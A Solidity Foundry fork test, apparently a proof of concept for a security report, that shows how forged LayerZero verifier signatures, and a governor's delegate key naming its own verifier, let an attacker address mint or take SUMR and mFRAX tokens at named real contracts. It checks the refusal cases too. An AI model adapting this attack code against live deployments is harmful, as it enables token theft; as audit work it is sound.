// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal pure returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; for (uint256 i; i < u.ot; i++) r[u.r.length + i] = u.o[i]; }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}
// Forked at block 26,740,000 for #7552 by skylenet:T-01a2d5ba-dc5c-7390-a76c-4dba9746ddbb: the weakest open route of two
// minters, whose card first ran another one, and SUMR's switch through its governor. The harness above is
// CPerezz:helper-01a2b9b9's MintersBelow25.t.sol.
// Run: RPC=<node URL> forge test -vv -j 1 --match-contract 'Weak7552|Gov7552' (via_ir = true, optimizer = true, evm_version = cancun)
contract Weak7552 is Lz {
    function go(address app, uint32 eid) internal { T t = T(Oa(app).token()); uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 10 ** t.decimals()); take(app, eid, 1e6, true); uint256 g = take(app, eid, s, false); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s); }
    function test_57558cb8_botanix() public { go(0x57558Cb8d6005DE0BAe8a2789d5EfaaE52dba5a8, 30376); } // mFRAX, from Botanix
    function test_194f360d_sonic() public { go(0x194f360D130F2393a5E9F3117A6a1B78aBEa1624, 30332); } // SUMR, from Sonic
}

struct Scp { uint32 eid; uint32 configType; bytes config; }
interface Sc { function setConfig(address, address, Scp[] calldata) external; }
interface Tl { function getMinDelay() external view returns (uint256); function executeBatch(address[] calldata, uint256[] calldata, bytes[] calldata, bytes32, bytes32) external payable; }
interface Gv { function timelock() external view returns (address); function token() external view returns (address); function peers(uint32) external view returns (bytes32); }

// SUMR's verifiers are set by its timelock 0x447bf9d1, whose one proposer is SUMR's governor on Ethereum 0x94f29e66. That
// governor queues in the timelock whatever a LayerZero message from its peer on Base says, and its own verifiers are
// set by its delegate 0x0f0fa894, a plain key. That key names a verifier of its own for the governor; the verifier's
// word queues a switch of SUMR's verifiers; a day later a stranger executes it; the new verifier alone then passes a
// message that mints. A stranger may not set the governor's verifiers, and before the delay the switch does not run.
contract Gov7552 is Lz {
    address constant APP = 0x194f360D130F2393a5E9F3117A6a1B78aBEa1624; address constant GOV = 0x94F29e66fE35Ee2BC03EC9D8C3fb6d9E183f3572;
    address constant KEY = 0x0f0fA89471259433b6955827226f19999D93c568; uint32 constant HUB = 30184; uint32 constant EID = 30332;
    function one(address app, uint32 eid, address dvn) internal view returns (address lib, Scp[] memory ps) {
        (lib,) = EP2.getReceiveLibrary(app, eid); Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory r = new address[](1); r[0] = dvn;
        ps = new Scp[](1); ps[0] = Scp(eid, 2, abi.encode(Ul(u.c, 1, 0, 0, r, new address[](0))));
    }
    function pass(address app, uint32 eid, address dvn, bytes memory m) internal returns (bool ok) {
        bytes32 peer = Oa(app).peers(eid); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; bytes32 g = keccak256(abi.encodePacked("pq", app, n));
        bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        (address lib,) = EP2.getReceiveLibrary(app, eid); Ul memory u = Lb(lib).getUlnConfig(app, eid); vm.prank(dvn); Lb(lib).verify(hd, ph, u.c);
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (!ok) return false;
        vm.prank(ME); EP2.lzReceive(Or(eid, peer, n), app, g, m, "");
    }
    function test_194f360d_governor() public {
        T t = T(APP); require(Gv(GOV).token() == APP, "governor votes in SUMR"); Tl tl = Tl(Gv(GOV).timelock()); require(EP2.delegates(APP) == address(tl), "timelock sets SUMR's verifiers"); require(EP2.delegates(GOV) == KEY, "key sets the governor's verifiers");
        address dG = vm.addr(k(75521)); address dA = vm.addr(k(75522));
        (address libG, Scp[] memory pG) = one(GOV, HUB, dG); (address libA, Scp[] memory pA) = one(APP, EID, dA);
        vm.prank(ME); (bool ok,) = address(EP2).call(abi.encodeCall(Sc.setConfig, (GOV, libG, pG))); require(!ok, "a stranger set the governor's verifiers"); emit log("a stranger may not set the governor's verifiers");
        bytes memory mint = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(1e6 * 1e6));
        require(!pass(APP, EID, dA, mint), "the new verifier counted before the switch"); emit log("before the switch, the new verifier's word is refused");
        vm.prank(KEY); Sc(address(EP2)).setConfig(GOV, libG, pG); emit log("the key set one verifier of its own for the governor's route from Base");
        address[] memory ta = new address[](1); ta[0] = address(EP2); uint256[] memory va = new uint256[](1); bytes[] memory ca = new bytes[](1); ca[0] = abi.encodeCall(Sc.setConfig, (APP, libA, pA)); bytes32 dh = keccak256("pq switch");
        require(pass(GOV, HUB, dG, abi.encode(uint256(7552), ta, va, ca, dh)), "governor refused"); emit log("that verifier's word alone: the governor queued the switch in the timelock");
        bytes32 salt = bytes20(GOV) ^ dh; emit log_named_uint("timelock delay, seconds", tl.getMinDelay());
        vm.prank(ME); (ok,) = address(tl).call(abi.encodeCall(Tl.executeBatch, (ta, va, ca, bytes32(0), salt))); require(!ok, "ran before the delay"); emit log("not executable before the delay");
        vm.warp(block.timestamp + tl.getMinDelay() + 1); vm.prank(ME); tl.executeBatch(ta, va, ca, bytes32(0), salt); emit log("a day later a stranger executed it");
        uint256 b = t.balanceOf(ME); require(pass(APP, EID, dA, mint), "mint refused");
        emit log_named_uint("forger got, whole tokens", (t.balanceOf(ME) - b) / 10 ** t.decimals()); require(t.balanceOf(ME) > b, "no mint");
    }
}
